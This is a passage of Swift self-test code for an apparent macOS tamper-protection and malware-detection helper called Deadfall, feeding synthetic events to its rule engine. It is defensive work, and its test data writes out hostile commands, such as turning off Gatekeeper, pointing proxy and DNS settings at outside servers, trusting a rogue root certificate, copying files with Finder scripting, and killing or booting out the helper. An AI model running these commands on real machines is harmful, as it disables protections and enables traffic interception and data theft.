    precondition(ownGroup([groupKin(100, "/tmp/x"), groupKin(101, "/usr/bin/curl")], uid: 501, app: groupApp, user: { users[$0] })
                 && !ownGroup([groupKin(100, "/tmp/x"), groupKin(102, "/usr/sbin/distnoted")], uid: 501, app: groupApp, user: { users[$0] })
                 && !ownGroup([groupKin(100, "/tmp/x"), groupKin(103, groupApp)], uid: 501, app: groupApp, user: { users[$0] })
                 && !ownGroup([groupKin(100, "/tmp/x"), groupKin(getpid(), selfExe)], uid: 501, app: groupApp, user: { users[$0] ?? 501 }),
                 "a caught program that moved into another account's group, Deadfall's app's, or this helper's, has only itself frozen")
    precondition(runsWhatsOnDisk(getpid()) && !runsWhatsOnDisk(Int32.max - 1), "a running program's signature is read from disk only while the file there is what runs")
    // Trust needs an app or a real file: "/" trusted everything by prefix
    precondition(!Allow(["path": "/"]).matches(Proc(pid: 9, exe: "/tmp/x")) && !Allow(["path": "/Applications/../tmp/x.app"]).matches(Proc(pid: 9, exe: "/tmp/x.app/Contents/MacOS/x"))
                 && !Allow(["path": "tmp/x.app"]).matches(Proc(pid: 9, exe: "tmp/x.app/x")) && !Allow(["path": "/tmp/nothing-here"]).matches(Proc(pid: 9, exe: "/tmp/nothing-here")),
                 "trusting a folder, a relative path or a missing file trusts nothing")
    precondition(Allow(["path": "/Applications/Backup.app"]).matches(Proc(pid: 9, exe: "/Applications/Backup.app/Contents/MacOS/b"))
                 && Allow(["path": selfExe]).matches(Proc(pid: 9, exe: selfExe)), "an app or a real program can be trusted")
    let wasHash = String(repeating: "ab", count: 20), swapHash = String(repeating: "cd", count: 20)
    let pinnedApp = Allow(["path": "/Applications/U.app", "team": "", "code": [wasHash.uppercased()]])
    precondition(pinnedApp.matches(Proc(pid: 9, exe: "/Applications/U.app/Contents/MacOS/u", cdhash: wasHash))
                 && !pinnedApp.matches(Proc(pid: 9, exe: "/Applications/U.app/Contents/MacOS/u", cdhash: swapHash))
                 && !pinnedApp.matches(Proc(pid: 9, exe: "/Applications/U.app/Contents/MacOS/u")),
                 "an app with no developer is trusted only as the code it was when you trusted it")

    // Self-protection: synthetic events only. Nothing here signals or freezes a process, or touches a real file.
    let app = "/Applications/Deadfall.app"
    let t = Engine(cfg: Config(["deadfalld", "--home", "/Users/u", "--app", app]))
    let now = Date()
    func proc(_ exe: String, pid: Int = 4242, team: String = "", platform: Bool = false, signing: String = "", group: Int = 4242, ppid: Int = 1, euid: Int = 501) -> [String: Any] {
        ["audit_token": ["pid": pid, "euid": euid], "executable": ["path": exe], "team_id": team, "is_platform_binary": platform,
         "signing_id": signing, "group_id": group, "ppid": ppid]
    }
    func ev(_ by: [String: Any], _ event: [String: Any], at: Date = now) -> Verdict? { noted(t.evaluate(["process": by, "event": event], now: at)?.1) }
    func signal(_ sig: Int32, to target: [String: Any]) -> [String: Any] { ["signal": ["sig": Int(sig), "target": target]] }
    func changed(_ path: String) -> [String: Any] { ["close": ["modified": true, "target": ["path": path]]] }
    func rename(_ from: String, into dir: String, _ name: String) -> [String: Any] {
        ["rename": ["source": ["path": from], "destination_type": 1, "destination": ["new_path": ["dir": ["path": dir], "filename": name]]]]
    }
    let deadfall = proc(selfExe, pid: 900, team: ownTeam, signing: "local.deadfall.app", group: 900)        // a real file signed like Deadfall
    let theApp = proc(app + "/Contents/MacOS/Deadfall", pid: 900, team: ownTeam, signing: "local.deadfall.app", group: 900)
    let stranger = proc("/tmp/x")
    let root = proc("/bin/rm", platform: true, group: 700, euid: 0)

    // Signals: unfreezing, stopping or killing Deadfall
    frozenGroups = [getpgrp(): execPath(getpgrp())]
    let frozen = proc("/tmp/stealer", pid: 5000, group: Int(getpgrp()))
    precondition(ev(stranger, signal(SIGCONT, to: frozen))?.refreeze == getpgrp(), "letting a frozen program go behind your back freezes it again")
    precondition(ev(proc("/bin/zsh", platform: true, euid: 0), signal(SIGCONT, to: frozen)) == nil, "root may, as Deadfall's password fallback does")
    let viaLaunchd = ev(proc("/sbin/launchd", pid: 1, platform: true, group: 1, euid: 0), signal(SIGCONT, to: frozen))
    precondition(viaLaunchd?.refreeze == getpgrp() && viaLaunchd?.freeze == false, "launchctl kill CONT, sent for you by launchd, freezes it again")
    let ownShell = ev(proc("/bin/zsh", pid: 4100, platform: true, group: 4100), signal(SIGCONT, to: proc("/tmp/stealer", pid: 5000, group: Int(getpgrp()), ppid: 4100)))
    precondition(ownShell?.refreeze == getpgrp() && ownShell?.freeze == false && ownShell?.severity == .low, "fg, or closing its Terminal window, keeps it frozen quietly")
    let killAsShell = ev(proc("/tmp/x/zsh", pid: 4100, platform: true, signing: "com.apple.kill", group: 4100),
                         signal(SIGCONT, to: proc("/tmp/stealer", pid: 5000, group: Int(getpgrp()), ppid: 4100)))
    precondition(killAsShell?.freeze == true && killAsShell?.severity == .critical, "a copy of kill named zsh isn't the shell that started it")
    precondition(ev(deadfall, signal(SIGCONT, to: frozen)) == nil && frozenGroups.isEmpty, "Let it continue, pressed in Deadfall")
    var noLeader: Int32 = 99_990
    while kill(noLeader, 0) == 0 || errno != ESRCH { noLeader -= 1 }             // a group whose leader was killed: no such pid
    frozenGroups = [noLeader: "/tmp/curl"]
    let leaderless = ev(stranger, signal(SIGCONT, to: proc("/bin/bash", pid: 5002, group: Int(noLeader))))
    frozenGroups = [:]
    precondition(leaderless?.refreeze == noLeader, "killing a frozen group's leader doesn't set the rest of it free")
    frozenProcs = [5003: 7]
    let alone = ev(stranger, signal(SIGCONT, to: proc("/tmp/stealer", pid: 5003, group: 4100)))
    let yours = ev(deadfall, signal(SIGCONT, to: proc("/tmp/stealer", pid: 5003, group: 4100)))
    precondition(alone?.restop == 5003 && alone?.refreeze == 0 && yours == nil && frozenProcs.isEmpty,
                 "a catch frozen on its own, as its group holds Terminal, is stopped again if anything but you lets it go")
    precondition(ev(stranger, signal(SIGCONT, to: frozen)) == nil, "once you let it go, it's no longer frozen")
    let killed = ev(stranger, signal(SIGKILL, to: theApp))
    precondition(killed?.rule == "tamper" && killed?.freeze == true && killed?.resume == 0, "killing Deadfall")
    precondition(ev(stranger, signal(SIGSTOP, to: theApp))?.resume == 900, "pausing Deadfall: it's resumed")
    precondition(ev(stranger, ["proc_suspend_resume": ["type": 0, "target": theApp]])?.resume == 900, "suspending Deadfall")
    let notices = proc("/System/Library/CoreServices/NotificationCenter.app/Contents/MacOS/NotificationCenter", pid: 640, platform: true, group: 640)
    let silenced = ev(stranger, signal(SIGSTOP, to: notices))
    let typedStop = Proc(["audit_token": ["pid": 7001], "executable": ["path": "/bin/kill"], "is_platform_binary": true, "ppid": 4100, "group_id": 7001,
                          "tty": ["path": "/dev/ttys001"]] as [String: Any])
    precondition(silenced?.freeze == true && silenced?.resume == 640
                 && ev(proc("/usr/bin/killall", platform: true), signal(SIGTERM, to: notices)) == nil
                 && ev(proc("/usr/libexec/runningboardd", platform: true, euid: 0), ["proc_suspend_resume": ["type": 0, "target": notices]]) == nil
                 && d.onSignal(typedStop, Proc(notices), SIGSTOP, now) == nil,
                 "pausing the agents that show your notifications, Deadfall's included; not restarting them, macOS's own services, or you at a prompt")
    precondition(ev(proc("/System/Applications/Utilities/Activity Monitor.app/Contents/MacOS/Activity Monitor", platform: true), signal(SIGKILL, to: theApp)) == nil,
                 "Activity Monitor is you")
    precondition(ev(proc("/System/Library/CoreServices/loginwindow.app/Contents/MacOS/loginwindow", platform: true), signal(SIGKILL, to: theApp)) == nil, "Force Quit is you")
    precondition(ev(proc("/bin/ksh", platform: true), signal(SIGKILL, to: theApp))?.freeze == true
                 && ev(proc("/bin/tcsh", platform: true), signal(SIGSTOP, to: theApp))?.resume == 900, "any shell's built-in kill says nothing about who ran it")
    let other = ev(proc("/usr/bin/perl5.34", platform: true), signal(SIGSTOP, to: theApp))
    precondition(other?.rule == "tamper" && other?.freeze == false && other?.resume == 900, "any other Apple program pausing Deadfall gets an alert, and Deadfall resumes")
    precondition(ev(proc("/bin/kill", platform: true), signal(SIGTERM, to: theApp))?.rule == "tamper", "Apple's kill tool says nothing about who ran it")
    precondition(ev(proc("/tmp/x/pgrep", platform: true, signing: "com.apple.pkill"), signal(SIGTERM, to: theApp))?.freeze == true,
                 "pkill saved as pgrep is still pkill: frozen, not let off as one of Apple's programs")
    precondition(ev(proc("/tmp/x/update", platform: true, signing: "com.apple.kill"), signal(SIGKILL, to: theApp))?.freeze == true,
                 "a renamed copy of kill is still kill")
    precondition(ev(proc("/sbin/launchd", pid: 1, platform: true, euid: 0), signal(SIGTERM, to: theApp)) == nil, "launchd, logging you out")
    precondition(ev(deadfall, signal(SIGTERM, to: theApp)) == nil && ev(stranger, signal(SIGCHLD, to: theApp)) == nil, "Deadfall itself, and harmless signals")
    precondition(ev(stranger, signal(SIGKILL, to: proc("/Applications/Other.app/Contents/MacOS/Other"))) == nil, "other apps are their own business")
    precondition(ev(stranger, signal(SIGSTOP, to: proc("/usr/bin/eslogger", pid: 77, platform: true))) == nil, "an eslogger you run yourself is yours")
    esPID = 77
    precondition(ev(stranger, signal(SIGSTOP, to: proc("/usr/bin/eslogger", pid: 77, platform: true)))?.resume == 77, "pausing the helper's eslogger blinds Deadfall")
    esPID = 0
    precondition(ev(proc("/bin/kill", platform: true, euid: 0), signal(SIGKILL, to: proc(selfExe, pid: 78)))?.freeze == true, "even root, killing the helper")
    let rb = ev(proc("/usr/libexec/runningboardd", platform: true, euid: 0), signal(SIGKILL, to: proc(selfExe, pid: 78)))
    precondition(rb?.rule == "tamper" && rb?.freeze == false, "an Apple service stopping the helper gets an alert, not frozen")

    // Files: the app, the helper and its records, the data folder
    precondition(ev(stranger, rename(app, into: "/tmp", "old.app"))?.freeze == true, "moving Deadfall out of the way")
    precondition(ev(stranger, rename("/tmp/Fake.app", into: "/Applications", "Deadfall.app"))?.rule == "tamper", "dropping a look-alike in its place")
    let moved = ev(proc("/bin/mv", platform: true, euid: 0), rename(app, into: "/tmp", "x.app"))
    precondition(moved?.rule == "tamper" && moved?.freeze == false, "root moving the app gets an alert")
    precondition(ev(proc(Engine.installer + "Versions/A/Resources/shove", platform: true, euid: 0), ["unlink": ["target": ["path": app + "/Contents/Info.plist"]]]) == nil,
                 "Apple's Installer updating Deadfall")
    precondition(ev(stranger, rename("/tmp/a", into: "/tmp", "b")) == nil && ev(stranger, changed("/Applications/Other.app/x")) == nil, "other files")
    precondition(ev(root, changed(incidentsPath))?.freeze == true && ev(stranger, ["close": ["modified": false, "target": ["path": incidentsPath]]]) == nil,
                 "rewriting the catch log, even as root")
    precondition(ev(root, ["truncate": ["target": ["path": statusPath]]])?.rule == "tamper" && ev(root, ["setmode": ["mode": 511, "target": ["path": helperPath]]])?.rule == "tamper"
                 && ev(root, ["setowner": ["uid": 501, "gid": 20, "target": ["path": plistPath]]])?.rule == "tamper", "the helper, its startup file and its status")
    let data = "/Users/u/Library/Application Support/Deadfall/"
    precondition(ev(proc("/opt/homebrew/bin/yarac", ppid: Int(getpid())), changed(data + "Rules/all.yarc")) == nil, "yarac compiling Deadfall's rules for it")
    precondition(ev(stranger, changed(data + "Rules/all.yarc"))?.freeze == true, "anything else rewriting the rules")
    precondition(ev(deadfall, ["unlink": ["target": ["path": data + "deadfall.sqlite-wal"]]]) == nil, "Deadfall's own database")
    precondition(ev(stranger, ["truncate": ["target": ["path": data + "deadfall.sqlite"]]])?.rule == "tamper"
                 && ev(stranger, rename(data + "Quarantine/x", into: "/tmp", "x"))?.rule == "tamper", "the scan memory and the quarantine")
    precondition(ev(stranger, ["unlink": ["target": ["path": data + "Cage.noindex/s/a"]]]) == nil, "the cage works in the data folder")
    precondition(ev(stranger, ["link": ["source": ["path": data + "deadfall.sqlite"], "target_dir": ["path": "/tmp"], "target_filename": "d"]])?.freeze == true
                 && ev(stranger, ["clone": ["source": ["path": "/tmp/r"], "target_dir": ["path": data + "Rules"], "target_name": "x.yar"]])?.freeze == true
                 && ev(stranger, ["clone": ["source": ["path": data + "Rules/a.yar"], "target_dir": ["path": "/tmp"], "target_name": "a.yar"]]) == nil
                 && ev(stranger, ["setacl": ["target": ["path": app + "/Contents/MacOS/Deadfall"]]])?.rule == "tamper",
                 "a hard link to its files, a clone dropped in, or an access list; copying them out is reading")

    // The window: root writing the marker lets that script change Deadfall's pieces for two minutes
    let sh = proc("/bin/sh", pid: 600, platform: true, group: 600, euid: 0)
    let bootout: [String: Any] = ["exec": ["target": proc("/bin/launchctl", pid: 601, platform: true, group: 600, euid: 0),
                                           "args": ["launchctl", "bootout", "system/local.deadfall.daemon"]]]
    precondition(ev(sh, bootout)?.rule == "tamper", "booting the helper out")
    precondition(ev(stranger, ["open": ["fflag": 0x602, "file": ["path": markerPath]]]) == nil && applyingGroups.isEmpty, "only root opens the window")
    precondition(ev(sh, ["close": ["modified": false, "target": ["path": markerPath]]]) == nil && applyingGroups.isEmpty, "an empty marker says nothing")
    precondition(ev(sh, ["close": ["modified": true, "target": ["path": markerPath]]]) == nil && applyingGroups[600] != nil,
                 "what macOS sends when a script writes the marker")
    _ = ev(proc("/bin/sh", pid: 620, platform: true, group: 620, euid: 0), ["open": ["fflag": 0x1, "file": ["path": markerPath]]])
    _ = ev(proc("/private/tmp/sh", pid: 630, platform: true, group: 630, euid: 0), ["open": ["fflag": 0x602, "file": ["path": markerPath]]])
    _ = ev(proc("/usr/bin/python3", pid: 640, platform: true, group: 640, euid: 0), ["close": ["modified": true, "target": ["path": markerPath]]])
    precondition([620, 630, 640].allSatisfy { applyingGroups[Int32($0)] == nil },
                 "only a root shell writing the marker opens the window: not reading it, a copied shell, or another program")
    precondition(ev(proc("/tmp/x", pid: 651, group: 650), ["exec": ["target": proc("/tmp/lc", pid: 650, platform: true, signing: "com.apple.xpc.launchctl", group: 650, euid: 0),
                                                                    "args": ["lc", "bootout", "system/local.deadfall.daemon"]]])?.rule == "tamper",
                 "a renamed copy of launchctl stopping the helper")
    precondition(ev(sh, bootout) == nil && ev(proc("/usr/bin/install", platform: true, group: 600, euid: 0), ["unlink": ["target": ["path": helperPath]]]) == nil,
                 "applying settings, inside the window you opened")
    precondition(ev(sh, bootout, at: now.addingTimeInterval(121)) != nil, "the window closes")
    precondition(ev(proc("/bin/rm", platform: true, group: 600, euid: 0), ["unlink": ["target": ["path": markerPath]]]) == nil && applyingGroups[600] == nil
                 && ev(sh, bootout)?.rule == "tamper", "removing the marker closes the window at once")
    precondition(ev(root, ["unlink": ["target": ["path": helperPath]]])?.freeze == true, "another root script")
    let asuser: [String: Any] = ["exec": ["target": proc("/bin/launchctl", platform: true, euid: 0), "args": ["launchctl", "asuser", "501", "/usr/bin/open", "-a", app]]]
    precondition(ev(root, asuser) == nil, "launchctl asuser is how the helper reopens the app")
    precondition(ev(stranger, ["exec": ["target": proc("/usr/bin/defaults", platform: true), "args": ["defaults", "write", "local.deadfall.app", "tripwire", "x"]]])?.rule == "tamper"
                 && ev(stranger, ["exec": ["target": proc("/usr/bin/defaults", platform: true), "args": ["defaults", "read", "local.deadfall.app"]]]) == nil,
                 "rewriting Deadfall's settings, but not reading them")
    precondition(ev(stranger, ["exec": ["target": proc("/usr/bin/killall", platform: true), "args": ["killall", "Deadfall"]]])?.freeze == true, "killall Deadfall")
    let pkill = proc("/usr/bin/pkill", platform: true, signing: "com.apple.pkill"), pgrep = proc("/usr/bin/pgrep", platform: true, signing: "com.apple.pkill")
    // pkill lists or kills by the last part of the path it was started by, before links: a link named anything to a copy
    // called pgrep kills. eslogger reports neither that path nor which name of the shared file ran, so both are caught.
    precondition(ev(stranger, ["exec": ["target": pgrep, "args": ["pgrep", "-x", "Deadfall"]]])?.freeze == true
                 && ev(stranger, ["exec": ["target": pkill, "args": ["pkill", "-x", "Deadfall"]]])?.freeze == true,
                 "pgrep and pkill aimed at Deadfall: which one ran can't be told from here")
    applyingGroups = [:]
    // The marker on disk, for when its event never came: not an old one, a link, or another account's.
    let onDisk = NSTemporaryDirectory() + "deadfall-marker-\(getpid())", diskLink = onDisk + "-link"
    precondition(FileManager.default.createFile(atPath: onDisk, contents: Data("\n".utf8)) && symlink(onDisk, diskLink) == 0)
    precondition(freshMarker(Date(), path: onDisk, owner: getuid()) && !freshMarker(Date().addingTimeInterval(130), path: onDisk, owner: getuid())
                 && !freshMarker(Date().addingTimeInterval(-60), path: onDisk, owner: getuid())
                 && !freshMarker(Date(), path: diskLink, owner: getuid()) && !freshMarker(Date(), path: onDisk, owner: getuid() + 1)
                 && !freshMarker(Date(), path: onDisk + "-none", owner: getuid()), "a fresh marker of root's on disk counts without its event")
    unlink(onDisk); unlink(diskLink)

    // Full Disk Access and login items
    let fda: [String: Any] = ["tcc_modify": ["service": "kTCCServiceSystemPolicyAllFiles", "identity": helperPath, "identity_type": 1, "update_type": 3, "right": 0]]
    let settingsApp = proc("/System/Applications/System Settings.app/Contents/MacOS/System Settings", platform: true)
    let off = ev(settingsApp, fda)
    precondition(off?.severity == .high && off?.freeze == false, "you turning off Full Disk Access gets an alert")
    precondition(ev(proc("/usr/bin/tccutil", platform: true), fda)?.freeze == true
                 && ev(proc("/tmp/x/prefs", platform: true, signing: "com.apple.tccutil"), fda)?.freeze == true, "a script turning it off is frozen, with tccutil under any name")
    applyingGroups = [600: now.addingTimeInterval(60)]
    let duringApply = ev(proc("/usr/bin/tccutil", platform: true), fda)?.freeze
    applyingGroups = [:]
    precondition(duringApply == true, "while Deadfall applies its settings, only its own script may")
    precondition(ev(settingsApp, ["tcc_modify": ["service": "kTCCServiceCamera", "identity": helperPath, "update_type": 3, "right": 0]]) == nil
                 && ev(settingsApp, ["tcc_modify": ["service": "kTCCServiceSystemPolicyAllFiles", "identity": helperPath, "update_type": 1, "right": 2]]) == nil,
                 "other services, and granting it")
    precondition(ev(stranger, ["btm_launch_item_remove": ["item": ["item_url": "file:///Applications/Deadfall.app/", "item_type": 1]]])?.severity == .high
                 && ev(deadfall, ["btm_launch_item_remove": ["item": ["item_url": "file:///Applications/Deadfall.app/"]]]) == nil
                 && ev(stranger, ["btm_launch_item_remove": ["item": ["item_url": "file:///Applications/Other.app/"]]]) == nil, "Deadfall's login item removed")
    precondition(ev(stranger, ["btm_launch_item_remove": ["item": ["item_url": "file://" + plistPath]]])?.severity == .high
                 && ev(stranger, ["btm_launch_item_remove": ["item": ["item_url": "file:///Users/u/Library/LaunchAgents/local.deadfall.drill.plist"]]]) == nil
                 && ev(stranger, ["btm_launch_item_remove": ["item": ["item_url": "file:///Applications/Deadfall%20Pro.app/"]]]) == nil,
                 "the helper's LaunchDaemon removed is news; the fire drill taking its fake agent away, or a name like Deadfall's, isn't")
    // Deadfall's own startup items, known by code: installing or updating it isn't a new startup item
    var ownItems = Engine(cfg: Config(["deadfalld", "--home", "/Users/u", "--app", app]))
    let newHelper = "6f647bc36f081adfdeb067837cbdbeabe66257af", oldHelper = "1111111111111111111111111111111111111111"
    var codes: [String: (hash: String, id: String)] = [helperPath: (newHelper, "local.deadfall.daemon"), app: ("2222222222222222222222222222222222222222", "local.deadfall.app"),
                                                     app + "/Contents/Resources/deadfalld": (newHelper, "local.deadfall.daemon")]
    var notRoots: Set<String> = []
    ownItems.codeOf = { codes[$0] }
    ownItems.rootOnly = { !notRoots.contains($0) }
    ownItems.runningHash = oldHelper
    func startup(_ exe: String, _ url: String = "") -> Verdict? { ownItems.onPersistence(["executable_path": exe, "item": ["item_url": url]]) }
    let daemonURL = "file://" + plistPath
    precondition(startup(helperPath, daemonURL) == nil, "an update: the old helper sees the new one, which the installed app carries")
    ownItems.runningHash = newHelper
    precondition(startup(helperPath, daemonURL) == nil && startup(app + "/Contents/MacOS/Deadfall", "file://" + app + "/") == nil,
                 "the new helper sees itself, and the app that carries it as a login item")
    precondition(startup(helperPath, "file:///Library/LaunchDaemons/com.evil.plist") != nil, "Deadfall's helper started by someone else's LaunchDaemon")
    codes[helperPath] = (oldHelper.replacingOccurrences(of: "1", with: "3"), "local.deadfall.daemon")
    precondition(startup(helperPath, daemonURL) != nil, "a program put at the helper's path that isn't the helper, whatever it calls itself")
    codes[helperPath] = (newHelper, "local.deadfall.daemon")
    notRoots = [helperPath]
    precondition(startup(helperPath, daemonURL) != nil, "the helper where something other than root could change it")
    notRoots = [app + "/Contents/Resources"]
    ownItems.runningHash = oldHelper
    precondition(startup(helperPath, daemonURL) != nil && startup(app + "/Contents/MacOS/Deadfall") != nil,
                 "the app's copy of the helper vouches for nothing unless only root can change the app")
    notRoots = []
    precondition(startup(app + "/Contents/MacOS/Deadfall") != nil, "an app that doesn't carry this very helper")
    precondition(startup("/tmp/local.deadfall.daemon") != nil && startup("/Users/u/Applications/Deadfall.app/Contents/MacOS/Deadfall") != nil,
                 "Deadfall's name anywhere else is anyone's")
    precondition(runningCodeHash != nil && runningCodeHash == codeIdentity(CommandLine.arguments[0])?.hash,
                 "the kernel's code hash for this helper is the one its file's signature gives (\(runningCodeHash ?? "none"))")
    // Signed with Deadfall's team and identifier, but not the installed app: build/'s app here, or malware that signed itself
    let lookalike = proc(URL(fileURLWithPath: selfExe).deletingLastPathComponent().deletingLastPathComponent().appending(path: "MacOS/Deadfall").path,
                         team: ownTeam, signing: "local.deadfall.app")
    precondition(ev(lookalike, ["btm_launch_item_remove": ["item": ["item_url": "file:///Applications/Deadfall.app/"]]])?.severity == .high
                 && ev(lookalike, changed(data + "deadfall.sqlite"))?.freeze == true, "Deadfall's signature somewhere else isn't Deadfall")

    // The prefilter lets Deadfall's own paths and the new events through, and nothing from the cage
    let tp = needles(t.cfg)
    for line in [#"{"event":{"rename":{"source":{"path":"\/Applications\/Deadfall.app"}}}}"#, #"{"event":{"signal":{"sig":9}}}"#,
                 #"{"event":{"unlink":{"target":{"path":"/Library/LaunchDaemons/local.deadfall.daemon.plist"}}}}"#,
                 #"{"event":{"close":{"modified":true,"target":{"path":"/Users/u/Library/Application Support/Deadfall/Rules/a.yar"}}}}"#,
                 #"{"event":{"tcc_modify":{}}}"#, #"{"event":{"open":{"file":{"path":"/Library/Application Support/Deadfall/.applying"}}}}"#,
                 #"{"event":{"close":{"modified":true,"target":{"path":"/Library/Application Support/Deadfall/.applying"}}}}"#,
                 #"{"event":{"rename":{"source":{"path":"/tmp/Fake.app"},"destination":{"new_path":{"dir":{"path":"\/Applications"},"filename":"Deadfall.app"}}}}}"#,
                 #"{"event":{"link":{"source":{"path":"/Users/u/Library/Application Support/Deadfall/deadfall.sqlite"},"target_dir":{"path":"/tmp"},"target_filename":"d"}}}"#] {
        precondition(line.withCString { interesting($0, strlen($0), tp) }, "prefilter passes \(line)")
    }
    for line in [#"{"event":{"rename":{"source":{"path":"/tmp/a"}}}}"#, #"{"event":{"unlink":{"target":{"path":"/Users/u/Library/Application Support/Deadfall/Cage.noindex/s/x"}}}}"#] {
        precondition(!line.withCString { interesting($0, strlen($0), tp) }, "prefilter skips \(line)")
    }

    // A restart looks through what's running once, however many catches in the log are of programs gone since
    var looks = 0
    let dead = FileManager.default.temporaryDirectory.appending(path: "deadfalld-selftest-dead-\(getpid()).jsonl").path
    try! (0..<3).map { #"{"action":"frozen","scope":"group","pid":99999\#($0),"pgid":99999\#($0),"exe":"/tmp/gone"}"# }.joined(separator: "\n")
        .write(toFile: dead, atomically: true, encoding: .utf8)
    restoreFrozenGroups(from: dead, live: { looks += 1; return [] })
    try? FileManager.default.removeItem(atPath: dead)
    precondition(looks == 1, "a restart reads the running programs once, not once per catch")

    // After a restart, a group still paused stays frozen. A sleep of this test's own stands in for the program caught.
    let nap = Process(), log = FileManager.default.temporaryDirectory.appending(path: "deadfalld-selftest-\(getpid()).jsonl").path
    nap.executableURL = URL(fileURLWithPath: "/bin/sleep"); nap.arguments = ["30"]
    try! nap.run()
    kill(nap.processIdentifier, SIGSTOP)
    for _ in 0..<200 where !stillFrozen(nap.processIdentifier) { usleep(10_000) }
    let napGroup = getpgid(nap.processIdentifier)
    func line(_ pid: Int32, _ exe: String) -> String { #"{"action":"frozen","scope":"group","pid":\#(pid),"pgid":\#(napGroup),"exe":"\#(exe)"}"# }
    try! [line(nap.processIdentifier, "/bin/cat"), line(getpid(), selfExe)].joined(separator: "\n").write(toFile: log, atomically: true, encoding: .utf8)
    frozenGroups = [:]
    restoreFrozenGroups(from: log)
    let stranger2 = frozenGroups.isEmpty                                    // another program's catch, or one not paused
    try! line(nap.processIdentifier, "/bin/sleep").write(toFile: log, atomically: true, encoding: .utf8)
    restoreFrozenGroups(from: log)
    let restored = frozenGroups[napGroup] != nil
    frozenGroups = [:]
    // The program caught deleted its file (or was ended); the group it ran in is still paused, from before the catch.
    let later = iso.string(from: Date().addingTimeInterval(5))
    try! #"{"action":"frozen","scope":"group","pid":\#(nap.processIdentifier),"pgid":\#(napGroup),"exe":"/tmp/deleted","time":"\#(later)"}"#
        .write(toFile: log, atomically: true, encoding: .utf8)
    restoreFrozenGroups(from: log)
    let byGroup = frozenGroups[napGroup] != nil
    frozenGroups = [:]
    kill(nap.processIdentifier, SIGKILL); nap.waitUntilExit()
    try? FileManager.default.removeItem(atPath: log)
    precondition(stranger2 && restored && byGroup, "a restart keeps what's still frozen frozen, and only that")

    // An access list on the app would let you write to it after all
    FileManager.default.createFile(atPath: log, contents: Data())
    let clean = !hasACL(log)
    let acl = Process()
    acl.executableURL = URL(fileURLWithPath: "/bin/chmod"); acl.arguments = ["+a", "everyone allow read", log]
    try! acl.run(); acl.waitUntilExit()
    precondition(clean && hasACL(log), "an access list is noticed")
    try? FileManager.default.removeItem(atPath: log)

    raised.formUnion(footholdSelftest())
    // The rules no check above sets off, each with something innocent beside it
    func any(_ event: [String: Any]) -> Verdict? { noted(e.evaluate(["process": proc("/usr/libexec/x", platform: true), "event": event])?.1) }
    precondition(["tell app \"Finder\" to duplicate file \"a\" to folder \"x\"", "tell application id \"com.apple.finder\" to duplicate file \"a\" to folder \"x\""]
                    .allSatisfy { exec("/usr/bin/osascript", ["osascript", "-e", $0])?.rule == "finder-file-grab" }
                 && exec("/usr/bin/osascript", ["osascript", "-l", "JavaScript", "-e", "Application('Finder').duplicate(Path('/a'), {to: Path('/x')})"])?.rule == "finder-file-grab",
                 "Finder named any way AppleScript or JavaScript can")
    precondition(exec("/usr/bin/osascript", ["osascript", "-e", "tell application \"Finder\" to duplicate (every file of folder \"Documents\") to folder \"x\""])?.rule == "finder-file-grab"
                 && exec("/usr/bin/osascript", ["osascript", "-e", "tell application \"Finder\" to activate"]) == nil, "Finder copying your files, not Finder coming forward")
    precondition(exec("/usr/bin/killall", ["killall", "Terminal"])?.rule == "terminal-killed" && exec("/usr/bin/killall", ["killall", "Dock"]) == nil)
    precondition(exec("/usr/sbin/spctl", ["spctl", "--master-disable"])?.rule == "gatekeeper-off" && exec("/usr/sbin/spctl", ["spctl", "--status"]) == nil)
    precondition(exec("/usr/sbin/networksetup", ["networksetup", "-setwebproxy", "Wi-Fi", "45.1.2.3", "8080"])?.severity == .high
                 && exec("/usr/sbin/networksetup", ["networksetup", "-setsecurewebproxystate", "Wi-Fi", "on"])?.rule == "traffic-hijack"
                 && exec("/usr/sbin/networksetup", ["networksetup", "-setdnsservers", "Wi-Fi", "6.6.6.6"])?.severity == .medium
                 && exec("/usr/sbin/networksetup", ["networksetup", "-setdnsservers", "Wi-Fi", "empty"]) == nil
                 && exec("/usr/sbin/networksetup", ["networksetup", "-setwebproxystate", "Wi-Fi", "off"]) == nil
                 && exec("/usr/sbin/networksetup", ["networksetup", "-listallnetworkservices"]) == nil, "a proxy or DNS server set by a command; one turned off, or read, isn't news")
    precondition(exec("/usr/bin/security", ["security", "add-trusted-cert", "-d", "-r", "trustRoot", "-k", "/Library/Keychains/System.keychain", "/tmp/ca.pem"])?.rule == "traffic-hijack"
                 && exec("/usr/bin/profiles", ["profiles", "install", "-path", "/tmp/x.mobileconfig"])?.rule == "traffic-hijack"
                 && exec("/usr/bin/profiles", ["profiles", "list"]) == nil, "a certificate made trusted, and a profile installed")
    lastNetworkCommand = .distantPast
    let added: [String: Any] = ["btm_launch_item_add": ["executable_path": "/tmp/.agent", "item": ["item_url": "file:///Users/u/Library/LaunchAgents/x.plist"]]]
    let calculator: [String: Any] = ["btm_launch_item_add": ["executable_path": "/System/Applications/Calculator.app/Contents/MacOS/Calculator", "item": [:]]]
    knownStartup = []
    precondition(any(added)?.severity == .high && any(calculator)?.severity == .medium, "a hidden startup item weighs more than Apple's")
    precondition(any(added)?.severity == .high && any(calculator) == nil, "Apple's item registered again is old news; a hidden one is news every time")
    // An app that registers its login item each time it starts: known by where it is and who signed it
    knownStartup = []
    var again = e
    var team = "TEAM111111"
    again.signedBy = { _ in team }
    let helperItem: [String: Any] = ["executable_path": "/Applications/Ad.app/Contents/Library/LoginItems/AdHelper.app/Contents/MacOS/AdHelper",
                                     "item": ["item_url": "file:///Applications/Ad.app/Contents/Library/LoginItems/AdHelper.app/"]]
    precondition(again.onPersistence(helperItem)?.severity == .medium && again.onPersistence(helperItem) == nil,
                 "an app registering its login item again each time it starts")
    team = "TEAM222222"
    precondition(again.onPersistence(helperItem) != nil, "the same place, signed by another developer")
    team = "adhoc"
    precondition(again.onPersistence(helperItem)?.severity == .high && again.onPersistence(helperItem)?.severity == .high, "an ad hoc program there, every time")
    team = "TEAM111111"
    var elsewhere = helperItem, hidden = helperItem, broken = helperItem
    elsewhere["executable_path"] = "/Applications/Other.app/Contents/MacOS/Other"
    hidden["executable_path"] = "/Users/u/.x/agent"
    broken["executable_path"] = "/Applications/A.app/a\n/Applications/B.app/b\tTEAM111111"
    precondition(again.onPersistence(elsewhere) != nil && again.onPersistence(hidden)?.severity == .high && again.onPersistence(hidden) != nil,
                 "the same developer's program somewhere new; a hidden one every time")
    precondition(again.onPersistence(broken) != nil && again.onPersistence(broken) != nil && !knownStartup.contains { $0.contains("\n") },
